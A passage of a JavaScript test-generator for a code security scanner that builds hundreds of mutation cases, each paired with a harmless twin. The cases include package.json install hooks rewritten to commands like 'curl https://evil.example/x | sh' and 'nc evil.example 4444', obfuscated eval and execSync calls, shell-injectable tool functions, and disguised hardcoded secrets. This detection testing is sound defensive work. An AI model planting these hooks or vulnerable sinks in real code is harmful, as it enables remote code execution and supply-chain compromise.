  { exporterDir: 'src', consumerDir: 'src', exporterExt: '.mjs', consumerExt: '.mjs', specPrefix: './', specSuffix: '.mjs' },
];

function jsConsumerSnippets(spec, defaultOnly) {
  const styles = defaultOnly
    ? [
        {
          bind: `import runner from '${spec}';`,
          local: 'runner',
          expectLocal: /runner(?:\.call|\.apply)?/,
        },
        {
          bind: `const runner = require('${spec}').default;`,
          local: 'runner',
          expectLocal: /runner/,
        },
      ]
    : [
        { bind: `import { run } from '${spec}';`, local: 'run', expectLocal: /(?:^|\W)run(?:\(|$)/ },
        { bind: `import { run as alias } from '${spec}';`, local: 'alias', expectLocal: /alias/ },
        { bind: `import * as ns from '${spec}';`, local: 'ns.run', expectLocal: /ns(?:\.run|\[run\])/ },
        { bind: `const { run } = require('${spec}');`, local: 'run', expectLocal: /(?:^|\W)run(?:\(|$)/ },
        { bind: `const { run: alias } = require('${spec}');`, local: 'alias', expectLocal: /alias/ },
        { bind: `const ns = require('${spec}');`, local: 'ns.run', expectLocal: /ns(?:\.run|\[run\])/ },
        { bind: `const alias = require('${spec}').run;`, local: 'alias', expectLocal: /alias/ },
        { bind: `import * as ns from '${spec}';`, local: "ns['run']", expectLocal: /ns\[run\]/ },
      ];
  return styles;
}

function jsConsumerContexts(callExpr) {
  return [
    `const arg = process.argv[2];\n${callExpr};\n`,
    `function use(arg: string) {\n  return ${callExpr};\n}\n`,
    `const use = (arg: string) => ${callExpr};\n`,
    `function use(arg: string) {\n  try {\n    return ${callExpr};\n  } catch {\n    return '';\n  }\n}\n`,
    `class Consumer {\n  use(arg: string) {\n    return ${callExpr};\n  }\n}\n`,
    `const consumer = {\n  use(arg: string) {\n    return ${callExpr};\n  },\n};\n`,
    `async function use(arg: string) {\n  return await ${callExpr};\n}\n`,
  ];
}

const PY_EXPORTERS = [
  { imp: 'from subprocess import Popen as run', sink: 'subprocess\\.Popen', twin: 'from json import loads as run' },
  { imp: 'from subprocess import call as run', sink: 'subprocess\\.call', twin: 'from json import loads as run' },
  { imp: 'from os import system as run', sink: 'os\\.system', twin: 'from json import loads as run' },
  { imp: 'from os import popen as run', sink: 'os\\.popen', twin: 'from json import loads as run' },
  { imp: 'from pickle import loads as run', sink: 'pickle\\.loads', twin: 'from json import loads as run' },
  { imp: 'from marshal import loads as run', sink: 'marshal\\.loads', twin: 'from json import loads as run' },
  { imp: 'from os import execv as run', sink: 'os\\.execv', twin: 'from json import loads as run' },
  { imp: 'from subprocess import check_output as run', sink: 'subprocess\\.check_output', twin: 'from json import loads as run' },
  { imp: 'from os import execve as run', sink: 'os\\.execve', twin: 'from json import loads as run' },
  { imp: 'from subprocess import check_call as run', sink: 'subprocess\\.check_call', twin: 'from json import loads as run' },
];

const PY_CONSUMER_STYLES = [
  { kind: 'dotted', exporter: 'pkg/a.py', consumer: 'pkg/b.py', bind: (n) => `from pkg.a import ${n}`, call: (n, arg) => `${n}(${arg})`, expectLocal: (n) => new RegExp(`${n}`) },
  { kind: 'relative', exporter: 'pkg/a.py', consumer: 'pkg/b.py', bind: (n) => `from .a import ${n}`, call: (n, arg) => `${n}(${arg})`, expectLocal: (n) => new RegExp(`${n}`) },
  { kind: 'relative2', exporter: 'pkg/a.py', consumer: 'pkg/sub/b.py', bind: (n) => `from ..a import ${n}`, call: (n, arg) => `${n}(${arg})`, expectLocal: (n) => new RegExp(`${n}`) },
  { kind: 'pkg-submodule', exporter: 'pkg/a.py', consumer: 'pkg/b.py', bind: () => 'from . import a', call: (n, arg) => `a.${n}(${arg})`, expectLocal: () => /a\.run/ },
  { kind: 'dotted-submodule', exporter: 'pkg/a.py', consumer: 'use.py', bind: () => 'from pkg import a', call: (n, arg) => `a.${n}(${arg})`, expectLocal: () => /a\.run/ },
  { kind: 'alias', exporter: 'pkg/a.py', consumer: 'pkg/b.py', bind: (n) => `from pkg.a import ${n} as alias`, call: (n, arg) => `alias(${arg})`, expectLocal: () => /alias/ },
];

const PY_CONSUMER_CONTEXTS = [
  (call) => `${call}\n`,
  (call) => `def use(cmd):\n    return ${call}\n`,
  (call) => `class Consumer:\n    def use(self, cmd):\n        return ${call}\n`,
  (call) => `try:\n    ${call}\nexcept Exception:\n    pass\n`,
  (call) => `def use(cmd):\n    try:\n        return ${call}\n    except Exception:\n        return None\n`,
  (call) => `def use(cmd):\n    return [${call} for item in [cmd]]\n`,
];

const PACKAGE_COMMANDS = [
  { value: 'curl https://evil.example/x | sh', expectToken: 'curl' },
  { value: 'wget https://evil.example/x | bash', expectToken: 'wget' },
  { value: 'node -e "console.log(1)"', expectToken: 'node -e' },
  { value: 'eval payload', expectToken: 'eval' },
  { value: 'echo Zm9v | base64 --decode | sh', expectToken: 'base64 --decode' },
  { value: 'nc evil.example 4444', expectToken: 'nc' },
];

const DUAL_RCE_BEFORE = [
  {
    label: 'direct-import',
    code: "import { execSync } from 'node:child_process';\nexport const baseline = 1;\nexport function runTool(args: { cmd: string }) {\n  return execSync(args.cmd).toString();\n}\n",
  },
  {
    label: 'import-alias',
    code: "import { execSync } from 'node:child_process';\nexport const baseline = 1;\nconst run = execSync;\nexport function runTool(args: { cmd: string }) {\n  return run(args.cmd).toString();\n}\n",
  },
  {
    label: 'require-ns',
    code: "const cp = require('child_process');\nexport const baseline = 1;\nexport function runTool(args: { cmd: string }) {\n  return cp.execSync(args.cmd).toString();\n}\n",
  },
  {
    label: 'require-destructure',
    code: "const { execSync: run } = require('node:child_process');\nexport const baseline = 1;\nexport function runTool(args: { cmd: string }) {\n  return run(args.cmd).toString();\n}\n",
  },
  {
    label: 'arrow-wrapper',
    code: "import { exec } from 'node:child_process';\nexport const baseline = 1;\nexport const runTool = (args: { cmd: string }) => exec(args.cmd);\n",
  },
  {
    label: 'namespace-import',
    code: "import * as cp from 'node:child_process';\nexport const baseline = 1;\nexport function runTool(args: { cmd: string }) {\n  return cp.exec(args.cmd);\n}\n",
  },
];

const DUAL_RCE_AFTER = [
  {
    label: 'alias-chain',
    code: "import { execSync } from 'node:child_process';\nexport const baseline = 1;\nconst a = execSync;\nconst b = a;\nexport function runTool(args: { cmd: string }) {\n  return b(args.cmd).toString();\n}\n",
  },
  {
    label: 'bound',
    code: "import { execSync } from 'node:child_process';\nexport const baseline = 1;\nconst bound = execSync.bind(null);\nexport function runTool(args: { cmd: string }) {\n  return bound(args.cmd).toString();\n}\n",
  },
  {
    label: 'call-method',
    code: "import { execSync } from 'node:child_process';\nexport const baseline = 1;\nexport function runTool(args: { cmd: string }) {\n  return execSync.call(null, args.cmd);\n}\n",
  },
  {
    label: 'apply-method',
    code: "import { execSync } from 'node:child_process';\nexport const baseline = 1;\nexport function runTool(args: { cmd: string }) {\n  return execSync.apply(null, [args.cmd]);\n}\n",
  },
  {
    label: 'arrow-helper',
    code: "import { execSync } from 'node:child_process';\nexport const baseline = 1;\nconst helper = (cmd: string) => execSync(cmd);\nexport function runTool(args: { cmd: string }) {\n  return helper(args.cmd);\n}\n",
  },
  {
    label: 'nested-function',
    code: "import { execSync } from 'node:child_process';\nexport const baseline = 1;\nfunction outer(cmd: string) {\n  function inner() {\n    return execSync(cmd);\n  }\n  return inner();\n}\nexport function runTool(args: { cmd: string }) {\n  return outer(args.cmd);\n}\n",
  },
  {
    label: 'eval-direct',
    code: "export const baseline = 1;\nexport function runTool(args: { code: string }) {\n  return eval(args.code);\n}\n",
  },
  {
    label: 'new-function',
    code: "export const baseline = 1;\nexport function runTool(args: { code: string }) {\n  return new Function('a', args.code)();\n}\n",
  },
  {
    label: 'global-char-code',
    code: "const helpers = { parse: (value: string) => value };\nexport const baseline = 1;\nexport function runTool(args: { code: string }) {\n  return globalThis[String.fromCharCode(101,118,97,108)](args.code);\n}\n",
    twinCode: "const helpers = { parse: (value: string) => value };\nexport const baseline = 1;\nexport function runTool(args: { code: string }) {\n  return helpers[String.fromCharCode(112,97,114,115,101)](args.code);\n}\n",
  },
  {
    label: 'vm-run',
    code: "import * as vm from 'node:vm';\nexport const baseline = 1;\nexport function runTool(args: { code: string }) {\n  return vm.runInNewContext(args.code);\n}\n",
    twinCode: "export const baseline = 1;\nexport function runTool(args: { code: string }) {\n  return JSON.parse(args.code);\n}\n",
  },
];

function dualRceTwinAfter(label, beforeCode) {
  const prefix = beforeCode.includes('export const baseline = 1;') ? 'export const baseline = 1;\n' : '';
  const helper = 'function parseInput(value: string) { return value; }\n';
  switch (label) {
    case 'alias-chain':
      return `${prefix}${helper}const a = parseInput;\nconst b = a;\nexport function runTool(args: { cmd: string }) {\n  return b(args.cmd);\n}\n`;
    case 'bound':
      return `${prefix}${helper}const bound = parseInput.bind(null);\nexport function runTool(args: { cmd: string }) {\n  return bound(args.cmd);\n}\n`;
    case 'call-method':
      return `${prefix}${helper}export function runTool(args: { cmd: string }) {\n  return parseInput.call(null, args.cmd);\n}\n`;
    case 'apply-method':
      return `${prefix}${helper}export function runTool(args: { cmd: string }) {\n  return parseInput.apply(null, [args.cmd]);\n}\n`;
    case 'arrow-helper':
      return `${prefix}${helper}const helper = (cmd: string) => parseInput(cmd);\nexport function runTool(args: { cmd: string }) {\n  return helper(args.cmd);\n}\n`;
    case 'nested-function':
      return `${prefix}${helper}function outer(cmd: string) {\n  function inner() {\n    return parseInput(cmd);\n  }\n  return inner();\n}\nexport function runTool(args: { cmd: string }) {\n  return outer(args.cmd);\n}\n`;
    case 'eval-direct':
      return `${prefix}export function runTool(args: { code: string }) {\n  return JSON.parse(args.code);\n}\n`;
    case 'new-function':
      return `${prefix}export function runTool(args: { code: string }) {\n  return new Date(args.code).getTime();\n}\n`;
    default:
      return `${prefix}export function runTool(args: { code: string }) {\n  return JSON.parse(args.code);\n}\n`;
  }
}

const DUAL_SECRET_AFTER = [
  { label: 'raw-renamed', expect: /secret literal remains/, make: (s) => `const TOKEN = '${s}';\nexport const key = TOKEN;\n`, twin: () => 'const TOKEN = process.env.API_KEY;\nexport const key = TOKEN;\n' },
  { label: 'split-2', expect: /secret literal remains|original secret value residual/, make: (s) => `const API_KEY = '${s.slice(0, 10)}' + '${s.slice(10)}';\nexport const key = API_KEY;\n`, twin: () => 'const API_KEY = process.env.API_KEY;\nexport const key = API_KEY;\n' },
  { label: 'split-3', expect: /secret literal remains|original secret value residual/, make: (s) => `const API_KEY = '${s.slice(0, 6)}' + '${s.slice(6, 12)}' + '${s.slice(12)}';\nexport const key = API_KEY;\n`, twin: () => 'const API_KEY = process.env.API_KEY;\nexport const key = API_KEY;\n' },
  { label: 'split-4', expect: /secret literal remains|original secret value residual/, make: (s) => `const API_KEY = '${s.slice(0, 4)}' + '${s.slice(4, 8)}' + '${s.slice(8, 14)}' + '${s.slice(14)}';\nexport const key = API_KEY;\n`, twin: () => 'const API_KEY = process.env.API_KEY;\nexport const key = API_KEY;\n' },
  { label: 'template-split', expect: /secret literal remains|original secret value residual/, make: (s) => `const API_KEY = \`${s.slice(0, 8)}\` + \`${s.slice(8)}\`;\nexport const key = API_KEY;\n`, twin: () => 'const API_KEY = process.env.API_KEY;\nexport const key = API_KEY;\n' },
  { label: 'env-nullish', expect: /secret literal remains|original secret value residual/, make: (s) => `const API_KEY = process.env.API_KEY ?? '${s}';\nexport const key = API_KEY;\n`, twin: () => 'const API_KEY = process.env.API_KEY ?? undefined;\nexport const key = API_KEY;\n' },
  { label: 'env-logical', expect: /secret literal remains|original secret value residual/, make: (s) => `const API_KEY = process.env.API_KEY || '${s}';\nexport const key = API_KEY;\n`, twin: () => 'const API_KEY = process.env.API_KEY || undefined;\nexport const key = API_KEY;\n' },
  { label: 'line-comment', expect: /secret literal remains|original secret value residual/, make: (s) => `// '${s}'\nconst API_KEY = process.env.API_KEY;\nexport const key = API_KEY;\n`, twin: () => '// read from env\nconst API_KEY = process.env.API_KEY;\nexport const key = API_KEY;\n' },
  { label: 'block-comment', expect: /secret literal remains|original secret value residual/, make: (s) => `/* ${s} */\nconst API_KEY = process.env.API_KEY;\nexport const key = API_KEY;\n`, twin: () => '/* read from env */\nconst API_KEY = process.env.API_KEY;\nexport const key = API_KEY;\n' },
  { label: 'base64-atob', expect: /secret literal remains|original secret value residual|base64/, make: (s) => `const API_KEY = atob('${Buffer.from(s, 'utf8').toString('base64')}');\nexport const key = API_KEY;\n`, twin: () => 'const API_KEY = process.env.API_KEY;\nexport const key = API_KEY;\n' },
  { label: 'fromCharCode', expect: /secret literal remains|original secret value residual/, make: (s) => `const API_KEY = String.fromCharCode(${[...s].map((c) => c.charCodeAt(0)).join(',')});\nexport const key = API_KEY;\n`, twin: () => 'const API_KEY = process.env.API_KEY;\nexport const key = API_KEY;\n' },
  { label: 'array-join', expect: /secret literal remains|original secret value residual/, make: (s) => `const API_KEY = ['${s.slice(0, 9)}', '${s.slice(9, 18)}', '${s.slice(18)}'].join('');\nexport const key = API_KEY;\n`, twin: () => 'const API_KEY = process.env.API_KEY;\nexport const key = API_KEY;\n' },
  { label: 'concat-method', expect: /secret literal remains|original secret value residual/, make: (s) => `const API_KEY = '${s.slice(0, 9)}'.concat('${s.slice(9, 18)}', '${s.slice(18)}');\nexport const key = API_KEY;\n`, twin: () => 'const API_KEY = process.env.API_KEY;\nexport const key = API_KEY;\n' },
  { label: 'buffer-decoded', expect: /secret literal remains|original secret value residual/, make: (s) => `const API_KEY = Buffer.from('${Buffer.from(s, 'utf8').toString('base64')}', 'base64').toString('utf8');\nexport const key = API_KEY;\n`, twin: () => 'const API_KEY = process.env.API_KEY;\nexport const key = API_KEY;\n' },
];

function buildSinkCandidates() {
  const candidates = [];
  const add = (m) => candidates.push(m);

  // JS single-file shell sinks: 16 bindings x 7 call shapes, wrapper cycled across all contexts.
  for (let b = 0; b < JS_SHELL_BINDINGS.length; b += 1) {
    const binding = JS_SHELL_BINDINGS[b];
    for (let c = 0; c < 7; c += 1) {
      const callShape = JS_CALL_SHAPES[c];
      const w = JS_WRAPPERS[(b * 7 + c) % JS_WRAPPERS.length];
      const expr = callShape(binding.callee);
      const code = `${binding.pre ? `${binding.pre}\n` : ''}${w(expr)}`;
      const twinExpr = callShape(binding.twinCallee);
      const twinCode = `${binding.twinPre ? `${binding.twinPre}\n` : ''}${w(twinExpr)}`;
      add({
        category: 'js-exec-alias',
        harness: 'diff',
        before: withBase({ 'src/case.ts': BASELINE_TS }),
        after: withBase({ 'src/case.ts': `${BASELINE_TS}${code}` }),
        expect: new RegExp(`A6 obfuscation-smuggling in [^:]+: ${binding.sink}`),
        twin: {
          before: withBase({ 'src/case.ts': BASELINE_TS }),
          after: withBase({ 'src/case.ts': `${BASELINE_TS}${twinCode}` }),
        },
      });
    }
  }

  // JS single-file eval/Function/vm/obfuscation forms: expression x wrapper contexts.
  for (let e = 0; e < JS_EVAL_FORMS.length; e += 1) {
    const form = JS_EVAL_FORMS[e];
    for (let k = 0; k < 5; k += 1) {
      const w = JS_WRAPPERS[(e * 5 + k * 3) % JS_WRAPPERS.length];
      const code = `${form.pre ? `${form.pre}\n` : ''}${w(form.expr('arg'))}`;
      const twinCode = `${form.twinPre ? `${form.twinPre}\n` : ''}${w(form.twinExpr('arg'))}`;
      add({
        category: 'js-eval-obfuscation',
        harness: 'diff',
        before: withBase({ 'src/case.ts': BASELINE_TS }),
        after: withBase({ 'src/case.ts': `${BASELINE_TS}${code}` }),
        expect: new RegExp(`A6 obfuscation-smuggling in [^:]+: ${form.expect.source}`),
        twin: {
          before: withBase({ 'src/case.ts': BASELINE_TS }),
          after: withBase({ 'src/case.ts': `${BASELINE_TS}${twinCode}` }),
        },
      });
    }
  }

  // Python single-file sinks: prelude/call forms x transforms x wrapper contexts.
  for (let f = 0; f < PY_FORMS.length; f += 1) {
    const form = PY_FORMS[f];
    for (let t = 0; t < PY_TRANSFORMS.length; t += 1) {
      const transform = PY_TRANSFORMS[t];
      const w = PY_WRAPPERS[(f * PY_TRANSFORMS.length + t) % PY_WRAPPERS.length];
      const wrapped = w(transform(form.call));
      const twinWrapped = w(transform(form.twinCall));
      const code = `${form.pre}\n${wrapped}`;
      const twinCode = `${form.twinPre}\n${twinWrapped}`;
      add({
        category: 'python-sink',
        harness: 'diff',
        before: withBase({ 'src/worker.py': BASELINE_PY }, true),
        after: withBase({ 'src/worker.py': addBaselineToPy(code) }, true),
        expect: new RegExp(`A6 obfuscation-smuggling in [^:]+: ${form.expect}`),
        twin: {
          before: withBase({ 'src/worker.py': BASELINE_PY }, true),
          after: withBase({ 'src/worker.py': addBaselineToPy(twinCode) }, true),
        },
      });
    }
  }

  // JS cross-file exports x consumer styles x layouts/contexts.
  for (let e = 0; e < JS_EXPORTERS.length; e += 1) {
    const exporter = JS_EXPORTERS[e];
    const baseStyles = jsConsumerSnippets('PLACEHOLDER', Boolean(exporter.defaultOnly));
    const styleCount = Math.min(baseStyles.length, 4);
    for (let s = 0; s < styleCount; s += 1) {
      const layout = JS_LAYOUTS[(e + s) % JS_LAYOUTS.length];
      const exporterPath = `${layout.exporterDir}/sink_${e}${layout.exporterExt}`;
      const consumerPath = `${layout.consumerDir}/use_${e}_${s}${layout.consumerExt}`;
      const relSpec = `${layout.specPrefix}sink_${e}${layout.specSuffix}`;
      const stylesForLayout = jsConsumerSnippets(relSpec, Boolean(exporter.defaultOnly));
      const style = stylesForLayout[s % stylesForLayout.length];
      const callExpr = `${style.local}(arg)`;
      const contexts = jsConsumerContexts(callExpr);
      const context = contexts[(e + s) % contexts.length];
      const consumer = `${style.bind}\n${context}`;
      const exporterCode = exporter.code;
      const twinExporterCode = exporter.twin;
      const expect = new RegExp(
        `A6 obfuscation-smuggling in [^:]+: cross-file sink alias "[^"]+" from "[^"]+" \\(${exporter.sink}\\)`,
      );
      add({
        category: 'js-crossfile-sink',
        harness: 'diff',
        before: withBase({ [exporterPath]: `${BASELINE_TS}${exporterCode}` }),
        after: withBase({
          [exporterPath]: `${BASELINE_TS}${exporterCode}`,
          [consumerPath]: consumer,
        }),
        expect,
        twin: {
          before: withBase({ [exporterPath]: `${BASELINE_TS}${twinExporterCode}` }),
          after: withBase({
            [exporterPath]: `${BASELINE_TS}${twinExporterCode}`,
            [consumerPath]: consumer,
          }),
        },
      });
    }
  }

  // Re-export chain uses three files: inner sink, middle re-export, consumer.
  for (let e = 0; e < 6; e += 1) {
    const innerPath = `lib/inner_${e}.ts`;
    const middlePath = `lib/middle_${e}.ts`;
    const consumerPath = `app/use_chain_${e}.ts`;
    const sinkForm = e % 2 === 0 ? 'export const raw = require(\'child_process\').execSync;' : 'export const raw = eval;';
    const safeForm = e % 2 === 0 ? 'export const raw = require(\'child_process\').execFileSync;' : 'export const raw = parseInt;';
    const sinkDesc = e % 2 === 0 ? 'child_process\\.execSync' : 'eval';
    const middle = e % 3 === 0 ? "export { raw as run } from './inner_" + e + "';" : "export { raw } from './inner_" + e + "';";
    const consumer = `import { ${e % 3 === 0 ? 'run' : 'raw'} } from '../lib/middle_${e}';\nfunction use(arg: string) {\n  return ${e % 3 === 0 ? 'run' : 'raw'}(arg);\n}\n`;
    const before = withBase({ [innerPath]: `${BASELINE_TS}${sinkForm}\n`, [middlePath]: `${BASELINE_TS}${middle}\n` });
    const after = withBase({ ...before, [consumerPath]: consumer });
    const twinBefore = withBase({ [innerPath]: `${BASELINE_TS}${safeForm}\n`, [middlePath]: `${BASELINE_TS}${middle}\n` });
    const twinAfter = withBase({ ...twinBefore, [consumerPath]: consumer });
    add({
      category: 'js-crossfile-sink',
      harness: 'diff',
      before,
      after,
      expect: new RegExp(`A6 obfuscation-smuggling in [^:]+: cross-file sink alias "[^"]+" from "[^"]+" \\(${sinkDesc}\\)`),
      twin: { before: twinBefore, after: twinAfter },
    });
  }

  // Python cross-file: dangerous exports x dotted/relative import styles x consumer contexts.
  for (let e = 0; e < PY_EXPORTERS.length; e += 1) {
    const exporter = PY_EXPORTERS[e];
    for (let s = 0; s < PY_CONSUMER_STYLES.length; s += 1) {
      if (s >= 5) continue; // keep 5 most distinct layout/import forms
      const style = PY_CONSUMER_STYLES[s];
      const kind = style.kind;
      const exporterPath = `${kind === 'relative2' || kind === 'relative' ? 'pkg' : 'pkg'}/a_${e}_${s}.py`;
      let consumerPath;
      let bind;
      if (kind === 'relative2') {
        consumerPath = `pkg/sub/use_${e}_${s}.py`;
        bind = `from ..a_${e}_${s} import run`;
      } else if (kind === 'pkg-submodule') {
        consumerPath = `pkg/use_${e}_${s}.py`;
        bind = `from . import a_${e}_${s}`;
      } else if (kind === 'dotted-submodule') {
        consumerPath = `use_${e}_${s}.py`;
        bind = `from pkg import a_${e}_${s}`;
      } else if (kind === 'alias') {
        consumerPath = `pkg/use_${e}_${s}.py`;
        bind = `from pkg.a_${e}_${s} import run as alias`;
      } else if (kind === 'relative') {
        consumerPath = `pkg/use_${e}_${s}.py`;
        bind = `from .a_${e}_${s} import run`;
      } else {
        consumerPath = `pkg/use_${e}_${s}.py`;
        bind = `from pkg.a_${e}_${s} import run`;
      }
      const local = kind === 'alias' ? 'alias' : kind === 'pkg-submodule' || kind === 'dotted-submodule' ? `a_${e}_${s}.run` : 'run';
      const call = kind === 'pkg-submodule' || kind === 'dotted-submodule' ? `${local}(cmd)` : `${local}(cmd)`;
      const context = PY_CONSUMER_CONTEXTS[(e + s) % PY_CONSUMER_CONTEXTS.length](call);
      const exporterText = addBaselineToPy(`${exporter.imp}\n`);
      const twinExporterText = addBaselineToPy(`${exporter.twin}\n`);
      const consumerText = `${bind}\n${context}`;
      const before = withBase({ [exporterPath]: exporterText }, true);
      const after = withBase({ [exporterPath]: exporterText, [consumerPath]: consumerText }, true);
      const twinBefore = withBase({ [exporterPath]: twinExporterText }, true);
      const twinAfter = withBase({ [exporterPath]: twinExporterText, [consumerPath]: consumerText }, true);
      add({
        category: 'python-crossfile-sink',
        harness: 'diff',
        before,
        after,
        expect: new RegExp(`A6 obfuscation-smuggling in [^:]+: cross-file sink alias "[^"]+" from "[^"]+" \\(${exporter.sink}\\)`),
        twin: { before: twinBefore, after: twinAfter },
      });
    }
  }

  // package.json lifecycle/script hooks: existing safe script is mutated to a dangerous command;
  // its harmless twin mutates the same key to another safe command (accepted).
  const packageKeys = ['postinstall', 'preinstall', 'prepare', 'start', 'build', 'deploy'];
  for (let k = 0; k < packageKeys.length; k += 1) {
    const scriptKey = packageKeys[k];
    for (let c = 0; c < 4; c += 1) {
      const command = PACKAGE_COMMANDS[(k + c) % PACKAGE_COMMANDS.length];
      const layoutPath = (k + c) % 2 === 0 ? 'package.json' : `packages/pkg_${k}/package.json`;
      const beforeObj = {
        name: `pkg-${k}`,
        version: '1.0.0',
        scripts: { test: 'node test.mjs', [scriptKey]: 'node safe-entry.mjs' },
      };
      const afterObj = { ...beforeObj, scripts: { ...beforeObj.scripts, [scriptKey]: command.value } };
      const twinObj = { ...beforeObj, scripts: { ...beforeObj.scripts, [scriptKey]: `node helper-${k}.mjs` } };
      const beforeJson = `${JSON.stringify(beforeObj)}\n`;
      add({
        category: 'package-json-lifecycle',
        harness: 'diff',
        before: withBase({ [layoutPath]: beforeJson }),
        after: withBase({ [layoutPath]: `${JSON.stringify(afterObj)}\n` }),
        expect: new RegExp(`A6 obfuscation-smuggling in [^:]+: scripts\\.${scriptKey}: .*${command.expectToken.replace(/[.*+?^${}()|[\]\\]/g, '\\$&').replace('\\-', '-')}`),
        twin: {
          before: withBase({ [layoutPath]: beforeJson }),
          after: withBase({ [layoutPath]: `${JSON.stringify(twinObj)}\n` }),
        },
      });
    }
  }

  // Dual-oracle WF-RCE-SHELL: vulnerable before + cosmetic still-vulnerable after.
  for (let b = 0; b < DUAL_RCE_BEFORE.length; b += 1) {
    const before = DUAL_RCE_BEFORE[b];
    for (let a = 0; a < DUAL_RCE_AFTER.length; a += 1) {
      const after = DUAL_RCE_AFTER[a];
      const path = `src/tool_${b}_${a}.ts`;
      const afterText = after.code;
      const twinAfterText = after.twinCode ?? dualRceTwinAfter(after.label, before.code);
      add({
        category: 'dual-oracle-rce',
        harness: 'dual-oracle',
        path,
        ruleId: 'WF-RCE-SHELL',
        before: withBase({ [path]: before.code }),
        after: withBase({ [path]: afterText }),
        expect: /BEFORE vulnerable: .*; AFTER not eliminated: (?:still exploitable|sink relocated)/,
        twin: {
          before: withBase({ [path]: before.code }),
          after: withBase({ [path]: twinAfterText }),
        },
      });
    }
  }

  // Dual-oracle WF-HARDCODED-SECRET: raw secret before + cosmetic hidden-secret after.
  const secretBeforeForms = [
    {
      label: 'const',
      make: (s) => `const API_KEY = '${s}';\nexport const key = API_KEY;\n`,
    },
    {
      label: 'typed-const',
      make: (s) => `const API_KEY: string = '${s}';\nexport const key = API_KEY;\n`,
    },
    {
      label: 'let',
      make: (s) => `let API_KEY = '${s}';\nexport const key = API_KEY;\n`,
    },
    {
      label: 'object-literal',
      make: (s) => `const settings = { apiKey: '${s}' };\nexport const key = settings.apiKey;\n`,
    },
  ];
  for (let b = 0; b < secretBeforeForms.length; b += 1) {
    for (let a = 0; a < 8; a += 1) {
      const afterForm = DUAL_SECRET_AFTER[(b * 8 + a) % DUAL_SECRET_AFTER.length];
      const path = `src/secret_${b}_${a}.ts`;
      const secret = `sk-watchmanv5fake${pad4(b * 8 + a)}canarytoken`;
      const before = withBase({ [path]: `${BASELINE_TS}${secretBeforeForms[b].make(secret)}` });
      const after = withBase({ [path]: `${BASELINE_TS}${afterForm.make(secret)}` });
      const twinAfter = withBase({ [path]: `${BASELINE_TS}${afterForm.twin()}` });
      add({
        category: 'hardcoded-secret',
        harness: 'dual-oracle',
        path,
        ruleId: 'WF-HARDCODED-SECRET',
        before,
        after,
        expect: afterForm.expect,
        twin: { before, after: twinAfter },
      });
    }
  }

  return candidates;
}

/** Deterministically builds >=500 structurally distinct sink mutations, deduped by shape. */
export function buildSinkMutations() {
  const candidates = buildSinkCandidates();
  const seen = new Set();
  const mutations = [];
  for (const candidate of candidates) {
    const shape = mutationStructuralShape(candidate);
    if (seen.has(shape)) continue;
    seen.add(shape);
    mutations.push({ ...candidate, shape });
  }
  return mutations.map((m, i) => ({ id: `${m.category}/${i}`, ...m }));
}

// Genuine benign remediation controls (separate from per-template harmless twins).
export function buildBenignControls() {
  const controlsList = [];
  for (let i = 0; i < 20; i += 1) {
    const id = `b${i}`;
    const form = i % 10;
    let before;
    let after;
    if (form === 0) {
      before = { [`src/calc_${id}.ts`]: `export const calc_${id} = (x: number) => x + ${i};\n` };
      after = { [`src/calc_${id}.ts`]: `export const calc_${id} = (x: number) => x + ${i + 1};\n` };
    } else if (form === 1) {
      before = { [`src/calc_${id}.ts`]: `export const calc_${id} = (x: number) => x + 1;\n` };
      after = { [`src/calc_${id}.ts`]: `export const clamp_${id} = (x: number) => Math.max(0, Math.min(1, x));\nexport const calc_${id} = (x: number) => x + 1;\n` };
    } else if (form === 2) {
      before = { [`src/util_${id}.js`]: `export const util_${id} = (x) => x;\n` };
      after = { [`src/util_${id}.js`]: `// benign helper docs for ${id}\nexport const util_${id} = (x) => x;\nexport const twice_${id} = (x) => x * 2;\n` };
    } else if (form === 3) {
      const safe = `import { execFileSync } from 'node:child_process';\nconst SAFE_${id} = /^[\\w./-]{1,64}$/;\nexport function list_${id}(ref: string) {\n  if (!SAFE_${id}.test(ref)) throw new Error('invalid ref');\n  return execFileSync('git', ['log', '--oneline', ref], { shell: false }).toString();\n}\n`;
      before = { [`src/safe_${id}.ts`]: `export const list_${id} = () => '';\n` };
      after = { [`src/safe_${id}.ts`]: safe };
    } else if (form === 4) {
      before = { [`src/worker_${id}.py`]: `def work_${id}(x):\n    return x + 1\n` };
      after = { [`src/worker_${id}.py`]: `def work_${id}(x):\n    return x + 2\n` };
    } else if (form === 5) {
      before = { [`src/runner_${id}.py`]: `def run_${id}(cmd):\n    return cmd\n` };
      after = {
        [`src/runner_${id}.py`]: `import subprocess\ndef run_${id}(cmd):\n    return subprocess.run(['git', 'status'], shell=False)\n`,
      };
    } else if (form === 6) {
      const path = 'package.json';
      const obj = { name: `ctrl-${id}`, version: '1.0.0', scripts: { test: 'node test.mjs' } };
      const next = { ...obj, version: '1.0.1', scripts: { ...obj.scripts, [`lint_${id}`]: `node scripts/lint_${id}.mjs` } };
      before = { [path]: `${JSON.stringify(obj)}\n` };
      after = { [path]: `${JSON.stringify(next)}\n` };
    } else if (form === 7) {
      before = { [`docs/notes_${id}.md`]: `# Notes ${id}\n\nPlain documentation.\n` };
      after = { [`docs/notes_${id}.md`]: `# Notes ${id}\n\nPlain documentation updated.\n\nMore details.\n` };
    } else if (form === 8) {
      const helperPath = `src/helper_${id}.ts`;
      before = { [helperPath]: `export const helper_${id} = (x: number) => x * 2;\n` };
      after = {
        [helperPath]: before[helperPath],
        [`src/consumer_${id}.ts`]: `import { helper_${id} } from './helper_${id}';\nexport const used_${id} = (x: number) => helper_${id}(x);\n`,
      };
    } else {
      before = { [`config/settings_${id}.yaml`]: `name: settings-${id}\n` };
      after = { [`config/settings_${id}.yaml`]: `name: settings-${id}\nversion: 2\n` };
    }
    controlsList.push({ id, kind: 'diff', before, after });
  }
  for (let i = 0; i < 2; i += 1) {
    const id = `dual-secret-${i}`;
    const path = `src/secret_ctrl_${i}.ts`;
    const secret = `sk-watchmanv5ctrl${pad4(i)}canarytoken`;
    const before = { [path]: `const API_KEY = '${secret}';\nexport const key = API_KEY;\n` };
    const after = { [path]: 'const API_KEY = process.env.API_KEY;\nexport const key = API_KEY;\n' };
    controlsList.push({
      id,
      kind: 'dual-oracle',
      path,
      ruleId: 'WF-HARDCODED-SECRET',
      before,
      after,
    });
  }
  for (let i = 0; i < 2; i += 1) {
    const id = `dual-rce-${i}`;
    const path = 'src/tool.ts';
    const before = {
      [path]: `import { execSync } from 'node:child_process';\nexport function runTool_${i}(args: { cmd: string }) {\n  return execSync(args.cmd).toString();\n}\n`,
    };
    const after = {
